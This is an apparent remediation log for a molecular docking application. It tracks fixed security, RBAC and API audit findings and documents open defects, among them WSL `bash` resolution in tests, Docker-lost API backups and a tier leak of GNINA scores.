**Remaining from Phase 12 untested-module list (14 UI modules — next pass):** `complexity_panel`, `export_panel`, `help_text`, `ligand_detail`, `ligand_input`, `onboarding`, `progress_panel`, `receptor_input`, `result_previews`, `results_table`, `run_comparison`, `station_selector`, `upgrade_panel`, `vs_metrics_panel`. **Reconciled 2026-07-09:** P12-002 (`viz/chimerax_export.py`, `viz/publication_plots.py`) and P12-003 (`chemistry/sascorer.py`, `sa_score/ertl_sascorer.py`) are `[FIXED]` — tests exist (`tests/test_chimerax_export.py`, `tests/test_publication_plots.py`, `tests/test_sascorer.py`). P12-001 was **partial** after Batch 23 (5/19); **Batch 25/25.1 + Batch 26 closed the remainder** — see Batch 26 / Current status snapshot (`[FIXED v2026-07-09 — Batch 26]`).

**Verification:** `pytest tests/test_results_filters.py tests/test_structure_viewer.py tests/test_admet_dashboard.py tests/test_results_scope.py tests/test_batch_run_helpers.py -q` → 32 passed.

## Batch 24 — Second-pass audit N-001–N-019 (ALL FIXED, verified 2026-07-09)

Second-pass findings from the 2026-07-09 auth/security/RBAC/API audit. **Do not re-open** unless you can prove a regression with file:line evidence. Related regressions: ~42 targeted tests green (see verification chat); key files `tests/test_medium_audit_n011_n013_n017.py`, `tests/test_low_audit_n018_n019.py`, plus N-001–N-010/N-012/N-014–N-016 coverage in existing API/auth/workspace/cloud/tier tests.

| ID | Sev | Area | Title | Fix summary | Primary evidence / tests |
|----|-----|------|-------|-------------|--------------------------|
| **N-001** | Critical | Security / API | Plaintext API keys in job store | Persist `hash_user_api_key(...)` only; ownership compares hashes (legacy plaintext tolerated); responses strip key | `api/server.py`, `api/auth.py`, `api/job_store.py`; `test_submit_job_persists_api_key_hash_only`, `test_per_user_key_job_store_persists_hash_only` |
| **N-002** | High | Auth / Desktop SSO | `desktop_auth_code` usable outside WebView | Scrub query param → reject unless `_is_desktop_webview()` → consume only in Arene Desktop | `ui/auth.py`; `test_enforce_sso_gate_desktop_auth_code_rejected_for_browser_ua`, `test_enforce_sso_gate_desktop_auth_code_establishes_session` |
| **N-003** | High | API / Data disclosure | Screening returns full history if CSV lacks `run_id` | Fail closed: skip/empty when job has `run_id` but CSV has no column | `api/server.py` `_load_screening_rows`; `test_screening_results_fail_closed_without_run_id_column` |
| **N-004** | High | Data integrity | Station delete under active pipeline/API/cloud job | `StationBusyError`; UI disables delete when busy | `workspace/manager.py`, `station_selector.py`; `test_delete_station_blocked_when_pipeline_lock_active` |
| **N-005** | High | RBAC | Chemist could download peer audit certificates | Gate certificate UI on `Permission.VIEW_AUDIT_TRAIL` | `admin_tab.py`; admin/compliance tests |
| **N-006** | High | Auth / RBAC | Last-Admin demotion → lockout | Refuse role change that leaves zero Admins (DB + UI) | `workspace_db` / `user_management.py`; `test_set_user_role_refuses_demoting_last_admin` |
| **N-007** | High | Auth / Deploy | Empty SSO cookie secret | Require `DOCKING_PRO_SSO_COOKIE_SECRET` ≥ 32 when SSO active (production + SSO gate) | `ui/auth.py`, `license_manager.py`; cookie-secret SSO gate tests |
| **N-008** | Medium | Webhooks | Unsigned webhook fail-open | `webhook_signing_required`; refuse unsigned send; production requires secret when URL set | `integrations/webhooks.py`; `tests/test_webhooks.py` |
| **N-009** | Medium | Security / API | Job `error` / SSE not redacted | `_redact_error_text` on job responses and SSE when redaction enabled | `api/server.py`; `test_job_error_redacted_when_api_redact_enabled`, `test_sse_error_redacted_when_api_redact_enabled` |
| **N-010** | Medium | Auth / RBAC | Pending demotion left API keys / desktop sessions live | `set_user_role(..., pending)` revokes credentials at DB layer | `workspace_db.py`, `user_management.py`; `test_set_user_role_pending_revokes_credentials` |
| **N-011** | Medium | RBAC / UI | Dry-run / Start Docking handlers skipped `RUN_JOBS` re-check | Re-check `can(Permission.RUN_JOBS)` before work | `ui/app.py`; `tests/test_medium_audit_n011_n013_n017.py` |
| **N-012** | Medium | API | `/jobs/dry-run` unthrottled | Same rate-limit pattern as job submit | `api/server.py`; `test_post_jobs_dry_run_rate_limit` / dry-run rate-limit tests |
| **N-013** | Medium | Science / UI | Top-N ranking used Vina under GNINA | Prefer `best_cnn_affinity` via `_primary_score_column` | `ui/app.py`, `pipeline/analysis.py`; medium audit N-013 test |
| **N-014** | Medium | Science / UI | Mixed-engine warning needed `run_id` | Warn from `scoring_engine` / `Scoring_Engine` columns without `run_id` | `matrix_results.py`; `test_warns_on_mixed_engines_without_run_id` |
| **N-015** | Medium | Cloud | Stale `batch_results.csv` short-circuit | Always sync from `job_dir` when provided | `cloud/job_submitter.py`; `test_sync_cloud_batch_results_overwrites_stale_csv` |
| **N-016** | Medium | Data integrity | Tier re-resolved mid-run | `freeze_tier_manager()` snapshot at pipeline start | `tier_manager.py`, `orchestrator.py`; `test_freeze_tier_manager_ignores_mid_run_env_change` |
| **N-017** | Medium | UI / RBAC | Archive results: no confirm + weak RBAC | Manager+ (`VIEW_AUDIT_TRAIL`) / Admin gate + two-step confirm | `ui/app.py`; medium audit N-017 test |
| **N-018** | Low | Auth / API | Desktop rate-limit IP-only (NAT contention) | `caller_request_identity` includes `X-Arene-Desktop`; default burst 45 | `api/auth.py`, `api/server.py`; `tests/test_low_audit_n018_n019.py` |
| **N-019** | Low | RBAC / UI | Save settings webhook without permission re-check | `_webhook_url_for_save` requires `MANAGE_CLOUD_BATCH` | `ui/app.py`; low audit N-019 tests |

**Also closed as prior baseline (do not re-litigate without regression proof):** Enterprise **E-001–E-046**, Science **S-001–S-005**, and residual follow-ups called out in the second-pass prompt (E-030 cancel, E-046 protomer, S-004 cofactor, E-023 summary SMILES redaction).

**Backlog hygiene this batch:** synced Findings-Table tags for IDs that were FIXED/ALREADY OK in batch notes but still untagged in some table rows; corrected stale P5-013 “remaining open” summary; reconciled P12-002/P12-003 vs leftover-module list.

## Batch 25 — Third-pass NEW/OPEN remediation (ALL FIXED, verified 2026-07-09)

Third-pass audit findings (post–Batch 24). Categorized fix prompts: [`docs/BATCH_25_FIX_PROMPTS.md`](docs/BATCH_25_FIX_PROMPTS.md). Verification: `pytest tests/test_batch25_fixes.py tests/test_tautomer_tools.py tests/test_webhooks.py` + scoped API/SDK tests → **68 passed**.

| ID | Sev | Area | Title | Fix summary | Primary evidence / tests |
|----|-----|------|-------|-------------|--------------------------|
| **NEW-001** `[FIXED v2026-07-09 — Batch 25]` | P1 | API / licensing | REST_API gate missing on job status/results/SSE | Same `Feature.REST_API` 403 on GET `/jobs/{id}`, `/results`, `/events` | `api/server.py`; `test_job_read_endpoints_require_rest_api_feature` |
| **NEW-002** `[FIXED v2026-07-09 — Batch 25]` | P1 | API / data-integrity | Job results summary station-wide fallback | Fail closed: run-scoped jobs require `runs/{run_id}/docking_summary_report.txt` | `api/server.py` `get_job_results`; `test_get_job_results_404_when_only_station_summary_exists` |
| **NEW-003** `[FIXED v2026-07-09 — Batch 25]` | P1 | UI / cancel | Cancel marked stale `_latest_run_id` | Prefer lock `run_id`; skip mark when pending | `ui/app.py`; `test_cancel_pipeline_source_prefers_lock_run_id_not_latest_marker` |
| **NEW-004** `[FIXED v2026-07-09 — Batch 25]` | P2 | Secrets / ops | `.env.backup*` not gitignored | Ignore `.env.backup*` / `.env.pre-upgrade*`; switch-tier warn | `.gitignore`; `scripts/switch-tier.sh` |
| **OPEN-P2-007** `[FIXED v2026-07-09 — Batch 25]` | P2 | Chemistry | Silent tautomer truncation | `_emit_run_warning` when cap hit | `tautomer_tools.py`; `test_enumerate_tautomers_warns_on_max_tautomers_truncation` |
| **OPEN-P5-008** `[FIXED v2026-07-09 — Batch 25 / 25.1]` | P2 | Dry-run / UX | Dry-run ignored expansion/pre-dock; complexity understated | Dry-run previews protonation/tautomer/pre-dock; empty → error; complexity includes `protonation_multiplier`; proxy caption | `dry_run.py`; `complexity_estimate.py`; `complexity_panel.py`; `test_complexity_estimate.py`; `test_complexity_panel_*` |
| **OPEN-P4-012** `[FIXED v2026-07-09 — Batch 25]` | P2 | CLI | CLI full run skipped validate | `main()` preflight via `validate_pipeline_config_file` when not dry-run | `orchestrator.py`; `test_orchestrator_main_preflight_when_not_dry_run` |
| **OPEN-P10-06** `[FIXED v2026-07-09 — Batch 25]` | P2 | Deps | `prody` missing from `requirements.txt` | Added `prody>=2.4.0` | `requirements.txt` |
| **NEW-005** `[FIXED v2026-07-09 — Batch 25]` | P3 | Webhooks | Single-shot delivery | 3 attempts + backoff in async worker | `webhooks.py`; `test_notify_run_webhook_async_does_not_raise_on_failure` |
| **NEW-006** `[FIXED v2026-07-09 — Batch 25 / 25.1]` | P3 | API / SDK | Unbounded screening rows | API `limit`/`offset`/`total_count`; SDK `screening_results(limit=, offset=)` + `screening_results_page` | `api/server.py`; `sdk/.../job.py`; `test_screening_results_pagination`; `test_screening_results_passes_limit_offset` |
| **NEW-007** `[FIXED v2026-07-09 — Batch 25]` | P3 | Docs | CLI receptor_validation missing `--target` | Example updated | `docs/CLI_QUICKSTART.md` |
| **NEW-008** `[FIXED v2026-07-09 — Batch 25]` | P3 | Docs | Academic API “403” vs connection refused | Clarified profile behavior | `docs/API_QUICKSTART.md` |
| **NEW-009** `[FIXED v2026-07-09 — Batch 25]` | P3 | SDK | HTTP timeout → generic `AreneError` | Raise `AreneTimeoutError` | `sdk/.../_http.py`; `test_http_timeout_raises_arene_timeout_error` |
| **NEW-010** `[FIXED v2026-07-09 — Batch 25]` | P3 | Compliance | Retention manual-only unclear | Admin caption: no cron/auto-purge | `admin_tab.py` |
| **NEW-011** `[FIXED v2026-07-09 — Batch 25]` | P4 | Desktop | JWT decode comment | Clarified provider-name-only (not auth) | `desktop/src-tauri/src/lib.rs` |
| **OPEN-P12-001** `[FIXED v2026-07-09 — Batch 25 / 25.1 partial]` | P3 | Testing | More UI helper coverage | `export_panel`, `progress_panel.progress_fraction`, `vs_metrics_panel.compute_vs_metrics_from_frame`, `help_text` keys | `tests/test_batch25_fixes.py`; `tests/test_batch25_partial_closure.py` |

**Also closed this batch:** Batch 14 customer image rebuild note → **`[ALREADY OK — verified 2026-07-09]`** (OCI scan found `app/.docking_pro_build_mode` = `customer` in `release/*/docking-pro-image.tar`).

### Batch 25.1 — Close remaining partials (verified 2026-07-09)

Closes the three gaps left after Batch 25. Verification: `pytest` Batch 25 + complexity + SDK job suite → **93 passed**.

| Gap | Fix |
|-----|-----|
| OPEN-P5-008 formula | `ComplexityEstimate.protonation_multiplier` (default ×2 when physiological protonation on; ×1 if dominant-only/disabled); panel formula updated |
| NEW-006 SDK | `Job.screening_results(limit=, offset=)` + `screening_results_page()`; `HttpClient.get(..., params=)` |
| OPEN-P12-001 | Tests for `progress_panel`, `vs_metrics_panel`, `help_text` (plus prior `export_panel`) |

## Batch 26 — Untagged re-verify + product/test closure (verified 2026-07-09)

Workstream A re-verified remaining untagged Phase rows; Chats 1–3 landed product fixes and tests. Chat 4 tags this file. Prompts: [`docs/BATCH_26_FIX_PROMPTS.md`](docs/BATCH_26_FIX_PROMPTS.md).

**Verification:** `tests/test_batch26_chat1.py` (Chat 1), `tests/test_results_table_helpers.py` + `tests/test_receptor_input_helpers.py` + `tests/test_complexity_panel_helpers.py` (Chat 2), `tests/test_batch26_chat3.py` (Chat 3).

### ALREADY OK — verified 2026-07-09

P11-008, P11-012, P11-013, P11-015, P4-017, P10-15, P2-006, P2-016, P2-019, P5-007, P7-015, P7-017, P7-018, P9-003; P3-015 upsert/crash-manifest row.

### WONTFIX

| ID | Reason |
|----|--------|
| P4-015 | Academic basic PDF intentional policy |
| P4-016 | Air-gap unbound license keys accepted |
| P4-018 | FS run history retained; UI Pro-gated |
| P10-13 | Legacy archive out of scope |
| P3-015 (cancel) | Documented cooperative cancel; UI uses SIGTERM cross-process |
| P9-013 | No WebView `:8000` API calls; CSP `:8501` OK |
| P9-014 | Keep docker-ensure + compose fast-path |
| P12-013 | `legacy/` cleanly isolated |

### FIXED (Chats 1–3)

| ID | Evidence |
|----|----------|
| **P10-11** | `scripts/verify-release.sh` else-warn; `test_verify_release_warns_when_desktop_smoke_not_executable` |
| **P10-07** | Bare `plip` removed from `requirements.txt` + install-order comment; `test_requirements_txt_documents_plip_install_order` |
| **P7-014** | `chimerax_export.py` counts success after PNG / script-only; render-fail test |
| **P7-013** | WSL GL gated via `DOCKING_PRO_CHIMERAX_GL=auto\|wsl\|host` |
| **P7-016** | `publication_plots.py` ADMET heuristic cols + triage caption; `test_publication_plots.py` |
| **P9-008** | Dropped unused `shell:allow-execute` / `allow-spawn`; `test_desktop_capabilities_drop_shell_execute_spawn` |
| **P9-001** | Splash elapsed + health status (`desktop/index.html`, `src-tauri/src/lib.rs`) |
| **P9-009** | PATH discovery difference documented in `docs/DEV_DESKTOP.md` |
| **P3-017** | `list_run_history` orphaned only when not live lock owner |
| **P11-007** | Audit `station_id` + `app_version`; station-safe load; `station_created` helper |
| **P11-009 / P11-010** | Ops note in `CUSTOMER_INSTALL.md` (shared MPLCONFIGDIR + `paths.rel()` fallback) |
| **P2-011** | `Stereocenters` / `Stereo_Warning` in CSV/Excel export; `test_stereo_export_*` |
| **P5-009** | `TIER_COMPARISON_ROWS` covers full `Feature` enum; `test_tier_comparison_rows_cover_customer_facing_features` |
| **P5-012** | `normalize_rcsb_pdb_id` 4-char check; `test_normalize_rcsb_pdb_id*` |
| **P6-015** | Batch display capped at 500 + download note; `test_show_capped_dataframe_limits_rows` |
| **P2-017** | SA heuristic naming/tooltip consistency |
| **P2-012 / P2-018 / P2-020–023** | Stereo round-trip, VS NaN edges, enantiomer helpers, ensemble worst/GNINA, tautomer `??`, warfarin R/S — `tests/test_batch26_chat3.py` |
| **P3-014** (test-coverage row) | `merge_run_defaults` + `validate_pipeline_config_file` tests (complexity row remains Batch 25.1) |
| **P3-012** (test-coverage row) | `remove_csv_row` + pose-glob + `find_archivable_results` (pre-dock filter-order row still open) |
| **P12-004** | `validate_receptor` fixture PDB pass/fail |
| **P12-014** | Protein_A PDF integration uses `tmp_path` (no skip) |
| **P5-011** | Sanitized SMILES/PDB user errors; redaction tests |
| **P5-015** | Onboarding checklist split Setup vs After first run |
| **P6-013** | `scores_df_to_vs_template` prefill (labels still required) |
| **P12-001** | Remaining UI helpers: `results_table`, `receptor_input`, `complexity_panel` |

### Still open (untagged / deferred)

P3-012 (pre-dock filter order), P3-018, P4-011, P5-014, P6-014, P7-019, P9-011, P12-005, P12-006, P12-007, P12-008, P12-010, P12-011, P12-012, P12-015.

Plus **R-001** (tests invoked `bash`, which resolves to the WSL launcher and could block — **fixed on
`main`** by #29; #28's duplicate fix was resolved into it), **R-002** (the API's own project backups are destroyed every time the shipped Docker
deployment is stopped, while the status endpoint reports them as good), **R-003**
(`GET /results/overview` is ungated and serves a once-Pro station's GNINA CNN affinities to an
Academic install, the matrix path putting a predicted pK in a `kcal/mol` column on every tier)
and **R-004** (a Pro or Enterprise install exports three permanently-empty CNN columns on every
Vina run), all found during the
2026-12 remediation pass rather than by the audit — see **Found during remediation** at
the end of this file.

**Closed this pass (2026-07-13):** P12-009 (GPU Dockerfile CI + `docker-compose.customer.gpu.yml`).

**Deferred:** Mac `.dmg` / Apple code-signing / notarization — Mac customers use Docker Desktop + browser/`start.sh` for now (see `CUSTOMER_INSTALL.md` GPU/Mac note).

**Hygiene:** NEW-006 / P2-007 / P5-008 / P10-06 findings-table rows were already tagged in Batch 25 — not re-touched.


## Found during remediation (not from the audit pass) — open

These were observed while fixing the audit findings, not reported by the audit itself.
They are **open and unowned** unless a row says otherwise.

### R-001 — Tests invoke `bash`, which resolves to the WSL launcher and can block forever

- **Status:** **FIXED and on `main`** (diagnosed 2026-12-18, fixed 2026-12-20, landed
  2026-12-21). #29 merged as `f094b1a`, bringing `tests/_bash.py`; #28's conflicting
  copy was resolved into it at `905e371` and #28 is `MERGEABLE` again. **The workaround
  below is no longer needed on `main`.** History, because the duplicate is the
  instructive part: it was fixed **twice, and the two fixes conflicted**. Both
  implemented fix idea 1 — resolve an **absolute** path
  and reject the System32 WSL launcher — in the same three test files, by different
  mechanisms:
    - [#28](https://github.com/arene19/docking-pro-pipeline/pull/28)
      (`claude/release-tooling-pr23`) adds `posix_shell()` to **`tests/conftest.py`**, with
      `@lru_cache(maxsize=1)`.
    - [#29](https://github.com/arene19/docking-pro-pipeline/pull/29)
      (`claude/test-bash-resolution`) adds a dedicated **`tests/_bash.py`**.
  `git merge-tree` reports **`changed in both`** for `test_customer_pack_asserts.py`,
  `test_cloud_job_submitter.py` and `test_beta_gate_fixes.py`. **Whoever merges must pick
  one mechanism, not take both** — the three call sites cannot import two helpers for the
  same job.
- **Decided 2026-12-20: reconcile at merge time, taking #29's `tests/_bash.py`.** #28 is not
  being rebased. The deciding reason is not which docstring reads better:
  `pyproject.toml:22` sets `--import-mode=importlib` and `tests/conftest.py:11-12` puts
  `tests/` on `sys.path` by hand, so `from conftest import posix_shell` imports that file a
  **second** time as a separate top-level module — its body runs twice and
  `@lru_cache(maxsize=1)` caches per module object (probed: three distinct objects). #30
  adds an autouse fixture to that same file, so duplicating its state is the wrong
  direction. `_bash.py` is a plain module imported once.
- **The resolution is per-line, not per-file.** Taking #29's whole version of those three
  files would silently drop two #28 changes that have nothing to do with the shell helper:
  the anchor fix in `test_start_sh_tightens_env_permissions_non_fatally` (16#8 deletes the
  `source <(sed` line it used to anchor on, so the old assertion cannot pass against #28's
  `start.sh`), and `capture_output=True` on the injected-script `subprocess.run` in
  `test_cloud_job_submitter.py`, which is fix idea 4 below. Keep #29's import and call
  sites; keep #28's anchor assertion and `capture_output`; delete `posix_shell()` from
  `conftest.py`. The full recipe and its post-merge check are in the merge notes.
  Either way the defect is closed and the suite then completes **with no exclusions**
  (3m47s via #28's form).
  Keep the workaround below on any branch that has neither.
- **Observed:** 2026-12-18, Windows 11, Python 3.12. Cost four confirming full-suite runs
  across three sessions before it was understood: #20's (wedged 4.8 h on 15.5 s of CPU),
  #22's first (~23%) and second (~43 s in), and #20's re-run (~72 s in).

**Root cause.** Several tests call `subprocess.run(["bash", ...])`. On Windows that goes
through `CreateProcess`, whose search order checks the **system directory before PATH**.
So `bash` resolves to `C:\WINDOWS\system32\bash.exe` — the **WSL launcher** — not to
Git Bash. When WSL is in a state where it waits (installing, starting a distro, no distro
configured), the launcher never returns and the test blocks forever. The parent pytest
shows the signature: ~0 CPU, a `bash.exe` child created at the log's last-write time, and
`wsl.exe` beneath it.

**Why this was invisible until now.** All 15 of the affected tests are *already* failures
in the 163-name Windows baseline. WSL used to exit quickly with an error, so they failed
fast and nobody looked. Something in WSL's state changed on 2026-12-18 and it began to
block instead. The bug was always there; only the symptom changed.

**The guards in the suite are wrong, and this part is a real defect.**
`tests/test_release_secrets.py:134` and `tests/test_update_from_pack.py:21` gate on
`shutil.which("bash")`, which searches **PATH only** and returns
`C:\Program Files\Git\usr\bin\bash.EXE`. That is not the binary `subprocess` will
run. Any guard of this shape gives a false sense of safety on Windows.

**Call sites** (`grep -rn '"bash"' tests/ src/`):

| File | Line | Exposure |
|---|---|---|
| `tests/test_cloud_job_submitter.py` | 137 | 1 test. Also passes no `capture_output`, so its pipes are undrained as well |
| `tests/test_customer_pack_asserts.py` | 143 | the shared `_run_assert()` helper — **14 tests** |
| `tests/test_beta_gate_fixes.py` | 22 | 1 test; skips only when no release pack is on disk |

**Fix ideas**, in the order they are worth doing:

1. Resolve the interpreter explicitly rather than by name — locate Git Bash (or
   `shutil.which`'s answer) and pass that **absolute path** to `subprocess`. This fixes
   the cause and makes the 15 tests meaningful on Windows instead of baseline noise.
2. Replace every `shutil.which(...)`-based guard with one that checks the path actually
   being executed.
3. Add `pytest-timeout` with a per-test limit, so a future block names its test instead
   of wedging the suite. Note the external `timeout 3000` wrapper is **not** sufficient:
   it sends SIGTERM, which Python on Windows does not reliably act on, and it leaves the
   same orphan behind.
4. Give `tests/test_cloud_job_submitter.py:137` a `capture_output` or file-backed stream,
   as 08#4 did for the PLIP subprocess in #23.

**Workaround, no longer needed** now #29 is on `main` — kept for branches cut before
`f094b1a`. It excluded exactly the 15 affected names, all baseline failures, leaving a
148-name baseline:

```
--ignore=tests/test_customer_pack_asserts.py
--deselect tests/test_cloud_job_submitter.py::test_slurm_script_escapes_project_name_command_injection
--deselect tests/test_beta_gate_fixes.py::test_assert_customer_pack_script_passes_scrubbed_release
```

**Not a product bug.** Nothing here affects shipped behaviour; `bash` is only invoked from
tests. But it is a genuine defect in the test suite, and on Windows it is capable of
burning an afternoon of wall clock with no result, which it has now done four times.

---

### R-002 — On the shipped Docker deployment the API's own project backups are destroyed every time the app is stopped, while the status endpoint still reports them as good

- **Status:** open, unowned. **Verified up to Docker semantics** 2026-12-20 by two
  sessions independently; **no container was run.**
- **Severity:** high. Silent data loss of the artifact a user makes specifically to
  protect against data loss, reported as present until the moment it is gone — and the
  trigger is closing the app, not some rare upgrade path.
- **Scope — read this before quoting the severity.** What is destroyed is only a backup
  created through `POST /ui/backup-projects`. The zips a customer accumulates by
  double-clicking `backup-projects.bat` live in the **host** `backups/` folder, are written
  by the launcher rather than by the API, and are untouched. The finding is "backups made
  through the API do not survive a stop", **not** "all backups are destroyed".
- **Where:** `src/docking_pro/api/backup_routes.py:34-47` (`_backup_candidates`,
  `backup_dir`), `docker-compose.customer.yml`, `docker-compose.customer.gpu.yml`,
  `Dockerfile`, `Dockerfile.gpu`.

**What happens.** `_backup_candidates()` returns
`[root/"backups", root/"data"/"backups"]` and `backup_dir()` returns the **first** one it
can create and write a probe file into. On the shipped customer deployment:

| Fact | Verified |
|---|---|
| `backups` is mounted in **no** compose file | `grep -l backups docker-compose*.yml` returns nothing |
| `DOCKING_PRO_ROOT=/app` | twice in each of `docker-compose.customer.yml` and `docker-compose.customer.gpu.yml` |
| `./data:/app/data` **is** mounted | both files, both services |
| No `USER` in either image | `Dockerfile`, `Dockerfile.gpu` — so the container runs as root |

So `/app/backups` is first, it is writable because nothing stops it being writable, and
`backup_dir()` therefore **always** returns it. The persistent `/app/data/backups` — which
*is* a bind mount to the host — is never reached. Every backup made through
`POST /ui/backup-projects` lands in the container's own writable layer.

That layer does not survive the container being **removed**, and `docker compose down`
removes it. **This is not only an upgrade path — it is the ordinary stop path**, found
2026-12-20 while writing this entry up:

- `stop-desktop.sh:22` — `docker compose ... down`. A script whose **entire purpose** is
  stopping the app. This is the strongest case: nobody can argue it is an unusual thing to
  run.
- `start.bat:136-138` — `echo Press any key to stop services (docker compose down)...` /
  `pause >nul` / `docker compose -f %COMPOSE_FILE% down`. The primary Windows launcher
  tears the container down on a keypress, and says so on screen in words the user will not
  connect to their backups.
- `start.sh:348`, `:350`, `:479` — all three print `docker compose ... down` as **the
  documented way to stop**, so the instruction the user is given is the same on every
  platform.
- `update-from-pack.sh:77` and `update-from-pack.bat:97` — the two upgrade paths, and
  **both reassure the operator about backups immediately after the teardown**:
  `update-from-pack.sh:79` prints `Copying app files (keeping .env, workspaces, runs,
  results, backups)...` two lines after the `down`, with the exclusion list at `:80`;
  `update-from-pack.bat` prints `Keeping workspaces, runs, results, backups, and .env`
  three lines after its own, with the `robocopy /XD` exclusion next. Both are telling the
  truth about the **host** folder, and the operator cannot tell that from their API-made
  backup surviving.
- `refresh.sh:21` then `:27` — `down`, then `up -d --build --force-recreate`.

**So there is no supported way to stop or upgrade this application that preserves an
API-created backup.** That does not change the severity — reachability below still governs
— but it removes any reading in which this is a corner case.

**The failure is not silent; it is reassuring, which is worse.** There are **three** places
where the product actively tells the operator their backups are fine:
`update-from-pack.sh:79`, `update-from-pack.bat:97`, and `GET /ui/backup-status`. Each is
individually truthful — the host folder really is kept, and the zip really does exist at
the moment status is called. An operator who goes looking for confirmation **finds it**,
twice on the upgrade path and once in the API. That is the characterisation to lead with,
not the deletion itself.

**That a removed container's writable layer does not survive is Docker semantics, not a
claim about this repository; every step above it is a fact about these files.**

Meanwhile `GET /ui/backup-status` goes on reporting that backup as the latest good one
right up until the container is replaced — so the failure mode is not merely "the backup
is gone", it is "the product said you had one".

**Mitigating, and the reason this is not catastrophic today:** `POST /ui/backup-projects`
has **no in-product caller at all** — it appears once in `src/` as its own route
definition (`backup_routes.py:202`), and `web/src/pages/ExportPage.tsx:565` tells the user
to "close the app and double-click `backup-projects.bat` in the install folder" instead.
The launcher writes to the host `backups/` folder, which is fine. So in practice a
customer's real backups are safe, and this bites whoever calls the API directly.

**Before acting on this, verify the one step nobody has.** Every claim above is static and
was checked twice, by two sessions, against these files. The single step neither could
check is the one the whole finding rests on: **that a removed container's writable layer
does not persist.** It is ordinary Docker behaviour and neither of us doubts it, but it has
not been exercised. Two sessions tried independently and both were stopped the same way:
the Docker client is installed at `/c/Program Files/Docker/Docker/resources/bin/docker`,
but `docker info` **hangs** — killed at 10 s here, at 20 s with exit 124 and no output on
either stream there. Not an error: the daemon is not running. Neither session started
Docker Desktop to get around it, since that is a heavy, user-visible change to the
machine.

**The check does not need the Arene install, and should not use it.** A throwaway
container from any stock image is enough:

1. `docker run -d --name probe <any image> sleep 600`
2. write a file inside it at a path that is **not** a mounted volume, e.g.
   `docker exec probe sh -c 'echo x > /app-probe.txt'`
3. `docker rm -f probe`, then start it again from the same image
4. look for `/app-probe.txt`

Thirty seconds, no compose stack, and no contact with the user's `workspaces`, `runs`,
`results` or `backups`. That is a safer instruction to leave behind than "run
`docker compose down` on your install and restart it", which would stop a running
deployment and, on a shared machine, disturb whatever else is using it.

Do this before writing any fix. The persuasive thing about this entry is the density of
verified detail, and **that density is itself a risk**: it makes the conclusion feel checked
when one load-bearing premise is not. A reader who has seen thirty verified facts does not
go looking for the thirty-first. It would be a poor outcome if the only unverified step in
a carefully checked finding were the wrong one.

**Fix — and one trap worth reading before starting.** Prefer a **persistent** candidate
rather than the first writable one.

- A **writability probe cannot distinguish the two candidates, because both are
  writable** — that is precisely why the current code picks the wrong one. The test has to
  be for persistence (a bind mount / different device), not for writability.
- **Do not simply reorder the list.** On a host-rooted install (`run_local.sh`,
  `DOCKING_PRO_ROOT=<install>`) `root/backups` is the *correct* location and is the folder
  the `backup-projects` launchers share; moving that install to `data/backups` would
  strand its existing zips and break that relationship.
- The variant with no behavioural risk is to **mount `./backups`** in both customer compose
  files, at the cost of a compose change customers must pull. The few-lines variant is to
  detect persistence and prefer it, leaving the host-rooted path alone.

**Adjacent, same function, separate concern:** `last_backup_status()` globs
`arene-projects-*.zip` across both candidates, so it reports whichever zip is newest
regardless of which tool wrote it. It does not misattribute the *contents* —
`describes_latest` gates `scope` and `stations` on the sidecar filename matching the zip
being reported — but it does report a file whose writer it cannot identify.

**Provenance.** Found while reviewing
[#24](https://github.com/arene19/docking-pro-pipeline/pull/24)'s retention defaults; it is
not #24's bug and was deliberately kept out of that PR. Pre-existing on `main`.
### R-003 — `GET /results/overview` serves GNINA CNN affinities to an Academic install, once labelled honestly and once as kcal/mol

- **Status:** open, unowned. Found 2026-12-29. **Verified by running the shipped functions
  on both tiers, host-side**; no end-to-end run through the real API or the built React
  bundle, **no pytest leg, nothing in the container.**
- **Severity:** medium. A paid-tier number reaching a tier that may not read it, and — the
  half that matters more — a predicted pK presented under a kcal/mol heading, where it
  reads as a bad binder and sorts backwards.
- **Scope — read this before quoting the severity, and before claiming a fix closed a
  professor-beta defect.** **A fresh Academic install cannot reach this at all.** The
  finding needs a `*_screening_results.csv` carrying real `best_cnn_affinity` values, and
  Academic cannot write one: both GNINA entry points open with `require_pro("GNINA AI rescoring")`
  and then `require_gnina_available()`, so no GNINA row is ever produced on Academic — the
  licence refuses it before the missing binary is even reached — and the canonical screening
  schema carries no CNN column, so a Vina run leaves none behind, not even an empty one. The
  file can only arrive from a **Pro or Enterprise run on the same station**, after a key lapses
  or support sets `DOCKING_PRO_FORCE_DOWNGRADE` to pin the install to Academic. This is a
  **downgrade-path tier leak**. Whoever fixes it **must not claim it closed a live
  professor-beta blocker**; it was never on the first-hour path.
- **Where** (cited by content, because line numbers in this file go stale and a stale one
  resolves to something that looks like an answer): `src/docking_pro/api/results_export_routes.py`
  — the route registered for `"/stations/{station_id}/results/overview"`;
  `src/docking_pro/shared/score_direction.py` — `primary_score_column`, `score_label`,
  `_has_values`; `src/docking_pro/shared/matrix_results.py` — the chunk that assigns
  `"Best_Affinity_kcal_mol": affinities`; `web/src/components/ResultsOverviewPanel.tsx` —
  the `AffinityHistogram` whose `scoreLabel` comes from the server.

**What happens.** The route authenticates, guards the station id and checks export
permission, and then does no feature check of any kind. Two reads inside it take the
per-target screening CSV straight off disk:

- the **scoped chart series**, which calls `primary_score_column(df, engine)` on the raw
  frame and ships `{ligand, score}` plus `score_label(score_col)` and `higher_is_better`;
- the **multi-target matrix**, via `build_multi_target_long_table`, which runs the same
  call and assigns the result into a field named `Best_Affinity_kcal_mol`, on which both
  that module and the route then pivot.

`primary_score_column` returns `best_cnn_affinity` for a gnina frame that holds any, and
`score_label` maps that column to `"CNN affinity (pK)"`. Neither function knows what a tier
is.

| Fact | Verified by |
|---|---|
| The route has **no** `_require_feature` | `grep -c '_require_feature'` over the file returns **12**: **11 call sites** plus the definition. None of the 11 is in this route; they guard `ADMET_DASHBOARD`, `BENCHMARK_PACK`, `DIVERSITY_EXPORT`, `MEDCHEM_PACK` (2), `PLIP` (2), `PUBLICATION_FIGURES` (3) and `RUN_COMPARISON` in sibling routes of the same file |
| `score_direction.py` is tier-blind | `grep -cie 'tier\|licen\|feature'` returns **0**; control: the same probe over `export/report_export.py` returns **34** |
| `matrix_results.py` is tier-blind | the same probe returns **0** |
| `score_label` says "CNN affinity (pK)" whenever the column is higher-is-better | `_HIGHER_IS_BETTER` holds `best_cnn_affinity` and `cnn_affinity` |
